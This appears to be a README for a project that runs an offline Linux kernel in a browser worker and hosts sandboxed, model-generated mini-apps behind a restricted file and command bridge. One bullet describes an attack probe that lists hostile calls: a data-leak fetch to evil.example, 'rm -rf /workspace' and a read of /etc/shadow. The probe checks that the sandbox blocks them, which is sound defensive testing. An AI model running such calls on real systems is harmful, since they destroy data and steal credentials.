# VM Runtime Mini-Apps

A browser-native evolution of [Voicebox](https://aifoc.us/voice-harness/): boots a real [Unkernel](https://unkernel.dev/) Linux 7.x kernel inside a browser Dedicated Worker (zero network, 9p `MemoryFs` at `/workspace`, and host command `/run/kw/bin/launch-app`) and mounts model-generated or blueprint HTML/JS mini-apps inside an opaque `<iframe sandbox="allow-scripts">` (`window.origin === "null"`, `connect-src 'none'`).

## Containment & Capabilities

- **Offline Linux 7.x Dedicated Worker (`public/daemon-worker.js`):** Boots `unkernel@0.3.0-261202-b033dc7` (`memoryMiB: 112`, no network stack) with seeded `/workspace/metrics.csv`, `/workspace/TODO.md`, `/workspace/app.log`, and `/workspace/apps/`.
- **Guest Host Command (`/run/kw/bin/launch-app`):** Guest scripts or the Room UI can publish HTML mini-apps into `/workspace/apps/<slug>.html` and trigger the browser Room to mount them.
- **Scoped `MessagePort` Bridge (`public/lib/mini-app-host.js`):** Transfers a private `MessagePort` exposing `window.vmBridge` (`readFile`, `writeFile`, `listFiles`, `exec`) restricted to `/workspace` and six allowlisted Linux commands (`awk`, `grep`, `sha256sum`, `wc`, `sort`, `head`).
- **Dynamic WebMCP Registration:** Mounted mini-apps call `document.modelContext.registerTool(...)` over their `MessagePort`, surfacing callable tools in the Room UI immediately.
- **Hostile Runtime App Attack Probe:** One-click probe verifies `fetch("https://evil.example/leak")`, `window.parent.document` / `localStorage`, and `vmBridge.exec("rm", ["-rf", "/workspace"])` / `vmBridge.readFile("/etc/shadow")` all fail closed.

## Development

```bash
npm install
npm run check
npm run dev
```

## Deploy

```bash
npm run deploy
```
